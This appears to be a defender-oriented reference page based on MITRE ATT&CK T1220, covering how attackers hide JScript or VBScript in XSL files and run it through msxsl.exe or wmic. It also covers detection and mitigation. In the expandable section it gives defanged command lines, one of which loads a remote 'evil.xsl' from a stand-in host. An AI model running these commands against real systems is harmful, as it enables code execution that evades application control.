---
title: XSL Script Processing
subtitle: They hide code inside an XML style sheet.
updated: Dec 22, 2026
setup-agent: off
copy-page: off
---

::: lineart storyboard
file:XSL file
gear:processor
bug:code runs
:::

## How it works

Attackers may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages.

Attackers may abuse this functionality to execute arbitrary files while potentially bypassing application control. Similar to [Trusted Developer Utilities Proxy Execution](/docs/security/t1127-trusted-developer-utilities-proxy-execution), the Microsoft common line transformation utility binary (msxsl.exe) can be installed and used to execute malicious JavaScript embedded within local or remote (URL referenced) XSL files. Since msxsl.exe is not installed by default, an attacker will likely need to package it with dropped files. Msxsl.exe takes two main arguments, an XML source file and an XSL stylesheet. Since the XSL file is valid XML, the attacker may call the same XSL file twice. When using msxsl.exe attackers may also give the XML/XSL files an arbitrary file extension.

::: details The longer story
Command-line examples:

* `msxsl.exe customers[.]xml script[.]xsl`

* `msxsl.exe script[.]xsl script[.]xsl`

* `msxsl.exe script[.]jpeg script[.]jpeg`

Another variation of this technique, dubbed “Squiblytwo”, involves using [Windows Management Instrumentation](/docs/security/t1047-windows-management-instrumentation) to invoke JScript or VBScript within an XSL file. This technique can also execute local/remote scripts and, similar to its [Regsvr32](/docs/security/t1218-system-binary-proxy-execution)/ "Squiblydoo" counterpart, leverages a trusted, built-in Windows tool. Attackers may abuse any alias in [Windows Management Instrumentation](/docs/security/t1047-windows-management-instrumentation) provided they use the /FORMAT switch.

Command-line examples:

* Local File: `wmic process list /FORMAT:evil[.]xsl`

* Remote File: `wmic os get /FORMAT:”https[:]//example[.]com/evil[.]xsl”`
:::

## The flow

```mermaid
flowchart TD
    A(["Attacker: XSL file"]) --> B["processor"]
    B --> C["code runs"]
    B -. "you can notice it in" .-> D[/"Process Creation"/]
    A -. "you can limit it with" .-> E{{"Execution Prevention"}}
```

## Tools and how they are used

| Tool | Kind | How it is used here |
| --- | --- | --- |
| [Astaroth](https://attack.mitre.org/software/S0373) | Malware | [Astaroth](https://attack.mitre.org/software/S0373) executes embedded JScript or VBScript in an XSL stylesheet located on a remote domain. |

## What to collect so you can see it

- Process Creation
- Module Load

## Where it has shown up

- During [Operation Dream Job](https://attack.mitre.org/campaigns/C0022), [Lazarus Group](https://attack.mitre.org/groups/G0032) used a remote XSL script to download a Base64-encoded DLL custom downloader.
- [Cobalt Group](https://attack.mitre.org/groups/G0080) used msxsl.exe to bypass AppLocker and to invoke Jscript code from an XSL file.
- [Higaisa](https://attack.mitre.org/groups/G0126) used an XSL file to run VBScript code.

## How you would notice

- **Windows:** Execution of XSL scripts via msxsl.exe or wmic.exe using embedded JScript or VBScript for proxy execution. Detection correlates process creation, command-line patterns, and module load behavior of scripting components (e.g., jscript.dll).

## What helps

- **Execution Prevention:** If msxsl.exe is unnecessary, then block its execution to prevent abuse by attackers.

## Where it fits

| Framework | Reference |
| --- | --- |
| **ATT&CK** | [T1220](https://attack.mitre.org/techniques/T1220) |
| **Tactic** | [Stealth](/docs/security/tactic-stealth) |
| **NIST CSF 2.0** | PR.PS Platform security |
| **D3FEND** | Executable Allowlisting, Executable Denylisting |
| **ATLAS** | No direct AI counterpart listed |
| **Platforms** | Windows |

The ATLAS links come from MITRE. The CSF and D3FEND entries are suggestions made for these lessons, based on the mitigations above; neither MITRE nor NIST publishes them.

---

Based on [MITRE ATT&CK](https://attack.mitre.org/) v20.1, lightly edited. © The MITRE Corporation, reproduced and distributed with the permission of The MITRE Corporation.
